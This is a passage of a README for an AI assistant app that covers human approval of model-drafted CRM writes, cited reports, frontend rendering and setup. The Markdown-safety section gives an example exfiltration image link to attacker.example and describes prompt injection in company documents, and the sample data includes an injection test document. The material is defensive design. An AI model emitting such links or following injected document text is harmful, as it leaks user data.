**The model only drafts.** It does not choose the approver or see the decision. The payload is frozen when the request is stored, so nothing written afterwards can change what is executed. A different change needs a new request.

**Carried out at most once.** Three checks sit between an approval and the write ([`services/approvals.py`](backend/app/services/approvals.py)):

- **Hash re-check.** The stored payload is hashed again and compared with the hash that was approved. If they differ, the request is marked `failed` and the tool is not called.
- **Idempotency key.** The request's id is sent to the tool as the key. A ticket records the request that created it in a unique column, so a repeated call returns the same ticket and writes nothing.
- **Conditional status update.** The outcome is recorded with `WHERE status = 'approved'`, so two executions cannot both record a result.

An update also carries the ticket version it was drafted against. If the ticket has changed since, the tool refuses the update and the request is marked `failed`; the approval panel warns about this before the decision.

| Status | Meaning |
|---|---|
| `pending` | Waiting for a decision |
| `approved` | Approved, not carried out yet. Seen only while the write is in progress, or when the CRM tool could not be reached; approving again retries |
| `executed` | The ticket was created or updated |
| `failed` | Approved, but refused at execution: the payload did not match its hash, or the ticket had changed |
| `rejected` | The approver said no. Nothing was changed |
| `cancelled` | The requester sent another message in the same thread before a decision |

### The CRM tool

The MCP server's two write tools ([`crm_tool.py`](mcp_server/crm_tool.py)) take an approval id and a payload:

| Tool | Does |
|---|---|
| `crm_create_ticket` | Creates the ticket the approved payload describes |
| `crm_update_ticket` | Changes the fields the approved payload names, if the ticket is still at the expected version |

The tool does not trust the backend to have checked the approval. Before it writes, it reads the request itself and refuses unless the request is `approved`, is for the same action, and has the same hash as the payload it was sent. It connects as the database role `crm_writer`, which can read and write tickets and can read four columns of `approval_requests`, and nothing else. Like the analytics tools, it needs the `MCP_AUTH_TOKEN` bearer token.

### Approvals API

| Endpoint | Does |
|---|---|
| `GET /api/approvals` | Lists the requests the user may see, newest first. Optional `status` filter |
| `GET /api/approvals/{id}` | One request, with the ticket it concerns and whether the user may decide it |
| `POST /api/approvals/{id}/approve` | Approves and carries out the request. Returns it as `executed` or `failed` |
| `POST /api/approvals/{id}/reject` | Rejects the request |

A decision returns 403 for someone who may not decide, 409 for a request that is already decided, and 503 when the request was approved but the CRM tool could not be reached. Approving resumes the requester's paused thread from the thread id stored on the request, so the approver never loads the requester's conversation.

### Audit events

Every step writes a row to `audit_logs`, in the same transaction as the step:

| Event | Actor | Written when |
|---|---|---|
| `approval_requested` | requester | A request is stored. Includes the payload, its hash, and the model that drafted it |
| `approval_cancelled` | requester | A new message in the thread replaces a pending request |
| `approval_approved`, `approval_rejected` | approver | A decision is recorded |
| `approval_decision_refused` | the person who tried | Someone who may not decide a request tries to |
| `tool_call` | approver | The CRM tool is called. Has the tool, its arguments, the outcome, and the ticket id and version |
| `approval_executed`, `approval_failed` | approver | The outcome is recorded, with the ticket id or the reason |

An approved change therefore reads `approval_requested`, `approval_approved`, `tool_call`, `approval_executed`. The approval is committed before the tool is called, so the log shows who released a write even if the backend stops during it.

### Tests

The tests script the model and run the real tool code against the database. They check that:

- no one can approve or reject their own request, and an analyst cannot decide any request;
- a payload changed after approval is not executed, and the tool refuses it on its own;
- approving twice creates one ticket, and a call whose reply was lost is retried without a second ticket;
- a request that is not approved cannot be executed, through the service or the tool;
- a pending approval resumes after a restart: the request is paused with one Postgres checkpointer and graph, then approved through a new connection pool and a new graph;
- an update for an older ticket version is refused, and a new message cancels the request that was waiting;
- each step writes its audit event, including a refused attempt, a failure, and a retry;
- the database refuses self-approval, a changed payload, a backward status change and a deleted request when written to directly;
- `crm_writer` can do nothing but read and write tickets.

The whole flow was also run by hand in a browser with the real model and MCP server, as an analyst and a manager.

### Known limitations

- **Tickets are only written.** There is no ticket page or lookup, and asking the chat about a ticket is not supported. The analytics questions read the sample dataset in `analytics.tickets`, not `crm_tickets`.
- **No stored "before" values.** The before column of an update is read from the live ticket. Once the update has run, the card shows only the new values.
- **One waiting request per thread.** Any new message in a thread cancels the request that was waiting there.
- **No notifications.** An approver sees a new request when they open or refresh the approvals panel.
- **Requests do not expire, and a failed request is final.** A refused update has to be asked for again.
- **The account id is checked when drafting only.** `crm_tickets.account_id` is not a foreign key to the analytics data.
- **The tool call's audit row is written after the call.** If the backend stops between the write and that row, the request stays `approved`; approving again returns the same ticket and records it.

## Stakeholder Report

A request such as "Write a report on P1 first-response performance last quarter against the support policy" goes to the report workflow ([`report.py`](backend/app/workflows/report.py)). It combines the documents and the analytics data the user's role may read into one cited report.

```text
load_views -> plan -> retrieve -> write_sql -> run_sql -> write_report
                         |           ^            |
                         |           +- refused --+
                         +-----------------------------> write_report
                            (no metric question, no SQL, or still refused)
```

1. **`load_views`** is the analytics workflow's node: the views the user's role may query.
2. **`plan`** has the model turn the request into one to three document searches and one question for those views, or none. A report request makes a poor search query: "Write a report on P1 first-response performance…" scores 0.48 against the section it needs, below the 0.50 threshold, while "first response targets by ticket priority" scores 0.57.
3. **`retrieve`** runs the knowledge workflow's `retrieve` node once per planned search and merges the passages.
4. **`write_sql`** and **`run_sql`** are the analytics workflow's nodes, with their retries. `write_sql` is asked the planned question instead of the request.
5. **`write_report`** has the model write a title and sections of statements. Each statement cites passages with quotes, says it rests on the query result, or both.

Because the evidence comes from the other workflows' own nodes, a report sees exactly what a knowledge or analytics answer would: retrieval is filtered by the session's role, the query runs with that role, and every analytics tool call is audited. The nodes run one after another, because they share the request's database session.

**Every statement is checked on its own**, by the backend, not the model:

- Its citations pass the same checks as a [cited answer](#cited-answers)'s: a chunk retrieved for this report, and a quote of at least three words found word for word in it.
- Every figure it states (any word with a digit, so "P1" and "2026" count) appears in its quotes or, if it rests on the query result, in that result. A number may be written as it is or rounded, and a share between 0 and 1 may be written as a percentage: 0.9285714 backs "92.9", 13.4 backs "13", and 2673000 backs "2,673,000". A figure worked out from the result, such as a difference or a total, is not backed, and neither is a fraction rounded to a whole number. Values the SQL filtered on (`'P1'` in `WHERE priority = 'P1'`) and parts of column names (`p90` in `p90_first_response_minutes`, which backs "P90" but not "90") also count, since the SQL and the column names are shown with the rows.
- It is backed by at least one of the two, and the model's choice of source is checked too. The model says whether a statement rests on the result, and a document claim could otherwise pass as data with no citation. So:
  - a statement that cites no passage must state at least one of the result's numeric values. "Every P1 ticket must be escalated", marked as data, is left out even though "P1" is in the rows;
  - in a statement that cites a passage, a figure missing from its quotes may come from the result only as a numeric value. A code, a label or a fragment of a date does not count, so a policy statement cannot take "30" from a date like 2026-09-30;
  - a statement that cites no passage may share at most 2 consecutive words with any retrieved passage. Text taken from a document must cite it, even when its figures happen to be in the result. "P1 tickets need a first response within 13 minutes", marked as data, is left out even when 13 is a value in the rows. The threshold comes from real reports: data statements shared at most 2 consecutive words with the documents, and statements restating a document shared 3–23.

**Every document-based statement therefore has a citation that passed the checks.** A statement either cites a passage, or ties itself to the result through a value it states without repeating a passage's wording.

**A statement that fails is left out**, and the report says how many were. A cited answer is rejected as a whole instead, because its prose may repeat the unsupported text. A report has no prose outside its statements, so dropping one removes that text completely. The title and headings are checked as well. Each of their words must appear in the statements they head, compared by a rough stem so "targets" matches "target" (for the title, in any kept statement). The exceptions are joining words ("and", "of", "against") and plain label words ("Overview", "Monthly", "Results"). A word with a digit must match exactly. A heading that fails is replaced with a label naming what backs its section ("From the documents", "From the data", or both). A title that fails becomes "Report". Either way, a note says so. "Escalation is mandatory" over statements that never say "mandatory" is replaced. If every statement fails, the chat returns 502. If the model writes none, or there were no passages and no rows, the reply is "insufficient evidence".

The reply's `report` holds the sections, each statement's `chunk_ids` and `from_table`, the number of statements left out, and notes written by the backend: no matching passages, no figures and why, statements left out, or labels replaced. `citations` lists the cited passages, and `table` the rows and SQL. The chat shows the report with citation markers after each statement, a "data" tag on statements that use the figures, and the rows and sources under it.

The tests script the model, retrieval and the analytics service. They check:

- what the reply contains;
- that retrieval and every tool call use the session's role;
- that the plan steers the reused nodes while the thread keeps the employee's request;
- each way a statement can fail, with the count and notes that result. This includes a policy claim marked as data with no citation, policy text marked as data whose figure is in the result, and a cited statement taking a date fragment or a code from the result;
- the overlap threshold from both sides: 2 shared words pass and 3 do not;
- reports without figures and reports without passages;
- the title and headings that are replaced, the ones that are kept, and which labels a statement backs;
- which figures a result backs;
- the audit rows through `/api/chat`.

Removing any one check from `report.py` makes a test fail. The demo request was also run several times with the real model and MCP server, as a manager and as an analyst, and in a browser. The manager's report states that 13 of 14 P1 tickets (92.9%) met the 30-minute first-response target in Q3 2026. That matches the dataset's answer.

### Known limitations

- **A report takes about 30 seconds.** It makes four model calls (route, plan, SQL, report), plus any SQL retries, one after another, and nothing is streamed.
- **Correct statements can be left out.** Any word with a digit counts as a figure. A statement that rewords one ("90th percentile" for a `p90` column, or "L3" when the quote does not include it) is dropped. The report counts how many were left out but does not say which.
- **One query per report.** The plan asks a single metric question, so a report that needs two unrelated sets of figures gets one of them.
- **A made-up claim can pass as data if its number happens to be in the result.** "P1 tickets have a resolution target of 14 hours", marked as data with no citation, is kept when 14 is one of the result's values, for example a ticket count. Its words are in no document, so the overlap check does not see it. A policy claim reworded enough to share at most 2 consecutive words with its passage also passes. In a statement that cites a passage, a number missing from the quote can likewise match a value in the result by chance.
  - **Not planned: a source label for each figure.** The backend can only check that a value exists in the named source, not what it means. A per-figure label would change the output format and the prompt without verifying anything new.
  - **Ways to close it:** tie each figure to a result column whose name must appear in the sentence, or have the backend write the data statements itself, at the cost of table-like prose.
- **The overlap threshold has a thin margin.** It was set from the demo reports, where the closest document statement shared 3 words and the closest data statement 2. A data statement that happens to repeat 3 words of a passage ("P1 tickets need …") is left out.
- **Statements that use the figures are checked only for their figures.** A statement that states one correct value and reads the rest of the result wrongly ("14 tickets were opened, most of them late") is not caught. The rows are shown under the report.
- **Headings are checked by their words, not their meaning.** A heading built from its statements' words can still reorder them into a claim they don't make. The stemming is rough, so some correct headings are replaced ("Process" does not match "processes").
- **A report needs the analytics service** for the data's "today", even when it uses no figures. When the service is down, a report request returns 503.

## Frontend

The Next.js app has two pages:

- **`/login`.** Email and password sign-in through `POST /api/auth/login`. The backend sets the httpOnly session cookie, so frontend code never sees the token. A visitor who is already signed in goes straight to the chat.
- **`/` (chat).** Shows the signed-in user and their role, and sends questions to `POST /api/chat`, with the conversation's `thread_id` after the first answer. An analytics answer is followed by its rows as a table and a collapsible SQL block (see [Analytics Route](#analytics-route)). A document answer is followed by its supported statements, each with numbered citations, and a list of sources. When the answer is plain prose that contains every claim word for word, the citation numbers appear inline after each sentence instead; Claude usually rewords its claims, so the list is the common case. Clicking a citation number or source opens the exact source passage beside the chat, with its document, section, file, and character range. "Insufficient evidence" answers and errors are shown in their own style. The backend's error message is shown for 502 and 503.
- **Reports.** A report answer shows its title, any notes (evidence that was missing, statements left out), and each section as a paragraph of statements. Each statement is followed by numbered citation markers and, if its figures come from the query result, a "data" tag. The rows, the SQL and the sources follow. The title and headings are rendered as text, and statements go through the same sanitizing Markdown renderer as answers (see [Stakeholder Report](#stakeholder-report)).
- **Model switch.** Opus, Sonnet and Haiku buttons above the message box choose the model for the next message (see [Choosing the Model](#choosing-the-model)). The choice starts at Opus and is remembered in the browser. While an answer is pending, its bubble names the model working on it, and every answer ends with the model that wrote it, for example "Answered by Claude Haiku 5.5".
- **Approvals panel.** Opens beside the chat from the "Approvals" button, which shows how many requests are waiting for the signed-in user's decision. Each request is a card with the frozen payload and a short fingerprint of its hash; an update is shown as a table of the changed fields, before and after. Approve and Reject appear only for someone who may decide. The same card appears in the chat under the message that made the request, and reloads from the server every 5 seconds while the request is open, so the requester sees the outcome without refreshing. The status always comes from the server. While a decision is being sent the buttons are disabled and further clicks are ignored, so a double click sends one request; the backend would also refuse a second one. Every value is rendered as text.

`proxy.ts` sends visitors without a session cookie from `/` to `/login`. It does not verify the cookie, because only the backend has the signing key. An expired session is caught when `/api/auth/me` or `/api/chat` returns 401, and the user is sent back to `/login`.

Signing out, or an expired session, loads `/login` as a full page instead of a client-side navigation. With Cache Components, Next.js keeps a page's React state when you navigate away, so the previous user's conversation would otherwise still be on screen for the next person who signs in on that browser.

### Rendering Markdown safely

Answers and source passages are rendered as Markdown (headings, lists, bold, tables). Both are untrusted: passages are company documents that may contain prompt-injection text, and an answer can be steered by them. [`components/Markdown.tsx`](frontend/components/Markdown.tsx) therefore:

- never parses raw HTML, so `<script>`, `<iframe>`, and event handlers show as plain text;
- runs `rehype-sanitize` with an allowlist that has **no images**, because a Markdown image such as `![](https://attacker.example/?q=secret)` would send data out as soon as it renders, without a click;
- keeps only `http`, `https`, and `mailto` links, and opens them in a new tab with `noopener noreferrer`.

`npm test` checks each of these. With the sanitizer removed, the image test fails.

### API types

The frontend's request and response types are generated from the backend's OpenAPI schema, so they cannot drift from the Pydantic models:

```bash
cd backend && python -m scripts.export_openapi   # writes frontend/openapi.json
cd frontend && npm run gen:api                   # writes lib/api-types.ts
```

Both files are committed. CI regenerates them and fails if either differs, so a backend schema change must ship with the updated types.

## Sample Data

[`data/documents/`](data/documents/) holds 16 synthetic documents for a fictional company, Corvane Systems, with mixed permissions: 9 for all roles, 4 for managers and admins, and 3 for admins only. Two of them exist to test safety rules: one contains a prompt-injection attempt, and one is restricted but answers a question an analyst might ask.

[`data/analytics/`](data/analytics/) holds the analytics dataset for the same company: 40 customer accounts, 1,500 tickets over 12 months, and monthly usage. See [`data/README.md`](data/README.md).

## Getting Started

**Prerequisites:** Python 3.12, Node.js 24, and Docker (Docker Desktop, or Docker Engine in WSL 2).

```bash
# 1. Configuration: set JWT_SECRET and MCP_AUTH_TOKEN, plus EMBEDDING_API_KEY (OpenAI) and ANTHROPIC_API_KEY
#    for search and answers. Change the analytics and CRM role passwords if the database is not local-only.
cp .env.example .env

# 2. Database
docker compose up -d

# 3. Python environment (shared by the backend and the MCP server)
python -m venv .venv
.venv\Scripts\activate            # Windows; on macOS/Linux: source .venv/bin/activate
pip install -e "backend[dev]" -e "mcp_server[dev]"

# 4. Create the tables and load sample data
cd backend
python -m scripts.reset_db

# 5. Chunk and embed the documents (needs EMBEDDING_API_KEY in .env, or EMBEDDING_PROVIDER=fake)
python -m scripts.ingest
```

Then start the backend and frontend (see below), open http://localhost:3000, and sign in as `analyst@example.com` with password `demo-password`. To see the permission rules at work, ask "What is the maximum renewal discount for an at-risk customer?" as the analyst, which returns "insufficient evidence", then sign out and ask again as `manager@example.com`, which returns a cited answer. The [demo recording](docs/media/v0.1-demo.webm) shows this flow.

To try an approval, start the MCP server as well. As the analyst, ask "Create a P2 ticket for ACC-1027: schedule a renewal call". In a private window, sign in as `manager@example.com`, open "Approvals" and approve it. The analyst's card changes to the new ticket number within a few seconds.

With the MCP server running, a manager can also ask "What share of P1 tickets got a first response within target last quarter?" for a table (13 of 14, 92.9%), and "Write a report on P1 first-response performance last quarter against the support policy" for a cited report.

### Running the services

| Service | Command (from its folder) | URL |
|---|---|---|
| Backend | `uvicorn app.main:app --reload` | http://localhost:8000/healthz, API docs at `/docs` |
| MCP server | `python server.py` | http://127.0.0.1:8001/mcp, health at `/healthz` |
| Frontend | `npm install` then `npm run dev` | http://localhost:3000 |

The frontend proxies `/api/*` to the backend, so the browser talks to a single origin. The proxy waits up to 3 minutes for an answer (`experimental.proxyTimeout` in `next.config.ts`). Next.js's default of 30 seconds is shorter than a report takes, and the proxy would answer 500 while the backend was still working.

### Database commands (from `backend/`)

| Command | What it does |
|---|---|
| `python -m scripts.seed` | Adds or updates the demo users and documents, reloads the analytics dataset, and sets the analytics and CRM roles' passwords from `.env`. Keeps any other data. Safe to run repeatedly. |
| `python -m scripts.reset_db` | Deletes all data, reruns every migration, and seeds. Refuses to run unless `DATABASE_URL` points at `localhost`. Run `scripts.ingest` afterward to restore the chunks. |
| `python -m scripts.ingest` | Seeds, then chunks and embeds every document. Only new or changed chunks are embedded. Safe to run repeatedly. |
| `python -m scripts.seed_analytics` | Replaces the analytics tables with the files in `data/analytics/`, and sets the analytics and CRM roles' passwords from `.env`. Always loads the same rows. |
| `python -m scripts.generate_analytics` | Rewrites the files in `data/analytics/`. Needed only to change the dataset. Needs no database. |
| `alembic upgrade head` | Applies new migrations. |
| `python -m scripts.export_openapi` | Writes the API schema to `frontend/openapi.json`. Run `npm run gen:api` in `frontend/` afterward. Needs no database. |

### Checks

These are the same checks CI runs on every push and pull request:

```bash
cd backend && ruff check . && ruff format --check . && pytest       # needs the database running
cd mcp_server && ruff check . && ruff format --check . && pytest   # needs the database running and seeded
cd frontend && npm run lint && npm run gen:api && npm run typecheck && npm test
```

CI also re-exports `openapi.json` and regenerates `lib/api-types.ts`, and fails if either differs from the committed file (see [API types](#api-types)).

## Project Structure

```text
frontend/               Next.js chat, report and approval interface
backend/                FastAPI API, LangGraph workflows, RAG, and approvals
backend/migrations/     Alembic database migrations
backend/scripts/        Seed, reset, ingestion, and OpenAPI export commands
backend/tests/          Backend unit, database, and security tests
mcp_server/             Analytics and CRM MCP tools (streamable HTTP)
mcp_server/tests/       MCP tool and safety tests
data/                   Sample documents and analytics data
docs/                   Architecture documentation
docs/media/             Demo recordings
docker-compose.yml      Local PostgreSQL + pgvector
.github/workflows/      CI pipeline
```
